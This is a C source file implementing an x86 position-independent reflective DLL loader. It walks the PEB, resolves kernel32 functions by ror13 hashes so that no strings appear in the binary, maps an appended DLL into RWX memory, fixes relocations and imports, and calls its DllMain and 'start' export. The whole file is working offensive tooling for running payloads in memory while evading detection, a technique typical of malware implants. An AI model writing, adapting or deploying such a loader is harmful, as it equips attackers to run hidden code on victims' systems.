/*
 * x86 PIC reflective DLL loader stub.
 * Appended after this stub: the raw NTP DLL bytes.
 * Zero .rdata — all data via ror13 hashes, no string constants.
 */

#include <stdint.h>

typedef struct { uint16_t e_magic; uint8_t pad[58]; uint32_t e_lfanew; } MY_DOS_HEADER;
typedef struct {
    uint16_t Machine, NumberOfSections;
    uint32_t TimeDateStamp, PointerToSymbolTable, NumberOfSymbols;
    uint16_t SizeOfOptionalHeader, Characteristics;
} MY_FILE_HEADER;
typedef struct {
    uint16_t Magic;
    uint8_t  MajorLinkerVersion, MinorLinkerVersion;
    uint32_t SizeOfCode, SizeOfInitializedData, SizeOfUninitializedData;
    uint32_t AddressOfEntryPoint, BaseOfCode, BaseOfData, ImageBase;
    uint32_t SectionAlignment, FileAlignment;
    uint16_t MajOSVer, MinOSVer, MajImgVer, MinImgVer, MajSubVer, MinSubVer;
    uint32_t Win32VersionValue, SizeOfImage, SizeOfHeaders, CheckSum;
    uint16_t Subsystem, DllCharacteristics;
    uint32_t SizeOfStackReserve, SizeOfStackCommit, SizeOfHeapReserve, SizeOfHeapCommit;
    uint32_t LoaderFlags, NumberOfRvaAndSizes;
    struct { uint32_t VirtualAddress, Size; } DataDirectory[16];
} MY_OPT_HEADER32;
typedef struct {
    uint8_t  Name[8];
    uint32_t VirtualSize, VirtualAddress, SizeOfRawData, PointerToRawData;
    uint32_t PointerToRelocations, PointerToLinenumbers;
    uint16_t NumberOfRelocations, NumberOfLinenumbers;
    uint32_t Characteristics;
} MY_SECTION_HEADER;
typedef struct {
    uint32_t Characteristics, TimeDateStamp;
    uint16_t MajorVersion, MinorVersion;
    uint32_t Name, Base, NumberOfFunctions, NumberOfNames;
    uint32_t AddressOfFunctions, AddressOfNames, AddressOfNameOrdinals;
} MY_EXPORT_DIR;
typedef struct {
    union { uint32_t Characteristics; uint32_t OriginalFirstThunk; };
    uint32_t TimeDateStamp, ForwarderChain, Name, FirstThunk;
} MY_IMPORT_DESC;
typedef struct {
    uint32_t VirtualAddress, SizeOfBlock;
} MY_BASE_RELOC;

typedef void* (__stdcall *fn_VirtualAlloc)(void*, uint32_t, uint32_t, uint32_t);
typedef void* (__stdcall *fn_LoadLibraryA)(const char*);
typedef void* (__stdcall *fn_GetProcAddress)(void*, const char*);
typedef int   (__stdcall *fn_DllMain)(void*, uint32_t, void*);

#define MEM_COMMIT   0x1000
#define MEM_RESERVE  0x2000
#define PAGE_EXECUTE_READWRITE 0x40

#define H_KERNEL32       0x8FECD63F
#define H_VirtualAlloc   0x91AFCA54
#define H_LoadLibraryA   0xEC0E4E8E
#define H_GetProcAddress 0x7C0DFCAA

__attribute__((section(".text$A")))
void rdll_entry(void) {
    /* PEB walk to find kernel32.dll */
    uint8_t *peb;
    __asm__ volatile ("movl %%fs:0x30, %0" : "=r" (peb));

    uint8_t *ldr = *(uint8_t**)(peb + 0x0C);
    uint8_t *head = *(uint8_t**)(ldr + 0x14);
    uint8_t *entry = head;
    uint8_t *k32 = 0;

    do {
        uint8_t *base = *(uint8_t**)(entry + 0x10);
        if (base) {
            uint16_t ulen = *(uint16_t*)(entry + 0x24);
            uint16_t *uname = *(uint16_t**)(entry + 0x28);
            int chars = ulen / 2;
            uint32_t h = 0;
            for (int i = 0; i < chars; i++) {
                uint16_t c = uname[i];
                if (c >= 'A' && c <= 'Z') c += 32;
                h = ((h >> 13) | (h << 19)) + c;
            }
            if (h == H_KERNEL32) { k32 = base; break; }
        }
        entry = *(uint8_t**)(entry);
    } while (entry != head);
    if (!k32) return;

    /* Resolve VirtualAlloc, LoadLibraryA, GetProcAddress from kernel32 */
    MY_DOS_HEADER *k32dos = (MY_DOS_HEADER*)k32;
    uint8_t *k32nt = k32 + k32dos->e_lfanew;
    MY_OPT_HEADER32 *k32oh = (MY_OPT_HEADER32*)(k32nt + 4 + sizeof(MY_FILE_HEADER));
    uint32_t exp_rva = k32oh->DataDirectory[0].VirtualAddress;
    if (!exp_rva) return;

    MY_EXPORT_DIR *edir = (MY_EXPORT_DIR*)(k32 + exp_rva);
    uint32_t *efuncs = (uint32_t*)(k32 + edir->AddressOfFunctions);
    uint32_t *enames = (uint32_t*)(k32 + edir->AddressOfNames);
    uint16_t *eords  = (uint16_t*)(k32 + edir->AddressOfNameOrdinals);

    fn_VirtualAlloc pVA = 0;
    fn_LoadLibraryA pLL = 0;
    fn_GetProcAddress pGPA = 0;
    int found = 0;

    for (uint32_t i = 0; i < edir->NumberOfNames && found < 3; i++) {
        const char *nm = (const char*)(k32 + enames[i]);
        uint32_t h = 0;
        const char *p = nm;
        while (*p) { h = ((h >> 13) | (h << 19)) + (uint8_t)*p; p++; }
        void *addr = k32 + efuncs[eords[i]];
        if      (h == H_VirtualAlloc)   { pVA  = (fn_VirtualAlloc)addr;   found++; }
        else if (h == H_LoadLibraryA)    { pLL  = (fn_LoadLibraryA)addr;   found++; }
        else if (h == H_GetProcAddress)  { pGPA = (fn_GetProcAddress)addr; found++; }
    }
    if (!pVA || !pLL || !pGPA) return;

    /* Locate appended DLL by scanning forward for MZ+PE signature */
    uint8_t *eip;
    __asm__ volatile (
        "call .Lhere\n"
        ".Lhere:\n"
        "popl %0\n"
        : "=r" (eip)
    );

    uint8_t *dll_base = 0;
    for (int i = 0; i < 65536; i++) {
        if (eip[i] == 'M' && eip[i+1] == 'Z') {
            MY_DOS_HEADER *d = (MY_DOS_HEADER*)(eip + i);
            uint32_t pe_off = d->e_lfanew;
            if (pe_off > 0x20 && pe_off < 0x1000) {
                uint32_t sig = *(uint32_t*)(eip + i + pe_off);
                if (sig == 0x00004550) {
                    dll_base = eip + i;
                    break;
                }
            }
        }
    }
    if (!dll_base) return;

    /* Map DLL PE into allocated memory */
    MY_DOS_HEADER *dos = (MY_DOS_HEADER*)dll_base;
    uint8_t *nt = dll_base + dos->e_lfanew;
    MY_FILE_HEADER *fh = (MY_FILE_HEADER*)(nt + 4);
    MY_OPT_HEADER32 *oh = (MY_OPT_HEADER32*)(nt + 4 + sizeof(MY_FILE_HEADER));

    uint8_t *mapped = (uint8_t*)pVA(0, oh->SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mapped) return;

    { uint8_t *s = dll_base, *d = mapped; uint32_t n = oh->SizeOfHeaders;
      while (n--) *d++ = *s++; }

    MY_SECTION_HEADER *sec = (MY_SECTION_HEADER*)(nt + 4 + sizeof(MY_FILE_HEADER) + fh->SizeOfOptionalHeader);
    for (int i = 0; i < fh->NumberOfSections; i++) {
        if (sec[i].SizeOfRawData > 0) {
            uint8_t *s = dll_base + sec[i].PointerToRawData;
            uint8_t *d = mapped + sec[i].VirtualAddress;
            uint32_t n = sec[i].SizeOfRawData;
            while (n--) *d++ = *s++;
        }
        if (sec[i].VirtualSize > sec[i].SizeOfRawData) {
            uint8_t *d = mapped + sec[i].VirtualAddress + sec[i].SizeOfRawData;
            uint32_t n = sec[i].VirtualSize - sec[i].SizeOfRawData;
            while (n--) *d++ = 0;
        }
    }

    /* Process relocations */
    uint32_t delta = (uint32_t)mapped - oh->ImageBase;
    if (delta && oh->DataDirectory[5].Size > 0) {
        MY_BASE_RELOC *reloc = (MY_BASE_RELOC*)(mapped + oh->DataDirectory[5].VirtualAddress);
        while (reloc->SizeOfBlock > 0) {
            uint32_t pg = reloc->VirtualAddress;
            uint32_t cnt = (reloc->SizeOfBlock - 8) / 2;
            uint16_t *ent = (uint16_t*)((uint8_t*)reloc + 8);
            for (uint32_t j = 0; j < cnt; j++) {
                if ((ent[j] >> 12) == 3) {
                    uint32_t *pp = (uint32_t*)(mapped + pg + (ent[j] & 0xFFF));
                    *pp += delta;
                }
            }
            reloc = (MY_BASE_RELOC*)((uint8_t*)reloc + reloc->SizeOfBlock);
        }
    }

    /* Process imports */
    if (oh->DataDirectory[1].Size > 0) {
        MY_IMPORT_DESC *imp = (MY_IMPORT_DESC*)(mapped + oh->DataDirectory[1].VirtualAddress);
        while (imp->Name) {
            char *dname = (char*)(mapped + imp->Name);
            void *mod = pLL(dname);
            if (mod) {
                uint32_t *thk = (uint32_t*)(mapped + imp->FirstThunk);
                uint32_t *othk = imp->OriginalFirstThunk ?
                    (uint32_t*)(mapped + imp->OriginalFirstThunk) : thk;
                while (*othk) {
                    if (*othk & 0x80000000)
                        *thk = (uint32_t)pGPA(mod, (const char*)(*othk & 0xFFFF));
                    else
                        *thk = (uint32_t)pGPA(mod, (char*)(mapped + *othk + 2));
                    thk++; othk++;
                }
            }
            imp++;
        }
    }

    /* Call DllMain */
    if (oh->AddressOfEntryPoint) {
        fn_DllMain dm = (fn_DllMain)(mapped + oh->AddressOfEntryPoint);
        dm((void*)mapped, 1, 0);
    }

    /* Find and call "start" export */
    MY_DOS_HEADER *mdos = (MY_DOS_HEADER*)mapped;
    uint8_t *mnt = mapped + mdos->e_lfanew;
    MY_OPT_HEADER32 *moh = (MY_OPT_HEADER32*)(mnt + 4 + sizeof(MY_FILE_HEADER));
    uint32_t mexp_rva = moh->DataDirectory[0].VirtualAddress;
    if (mexp_rva) {
        MY_EXPORT_DIR *medir = (MY_EXPORT_DIR*)(mapped + mexp_rva);
        uint32_t *mfuncs = (uint32_t*)(mapped + medir->AddressOfFunctions);
        uint32_t *mnames = (uint32_t*)(mapped + medir->AddressOfNames);
        uint16_t *mords  = (uint16_t*)(mapped + medir->AddressOfNameOrdinals);
        for (uint32_t i = 0; i < medir->NumberOfNames; i++) {
            const char *en = (const char*)(mapped + mnames[i]);
            if (en[0]=='s' && en[1]=='t' && en[2]=='a' && en[3]=='r' && en[4]=='t' && en[5]==0) {
                void (*fn)(void) = (void(*)(void))(mapped + mfuncs[mords[i]]);
                fn();
                break;
            }
        }
    }
}
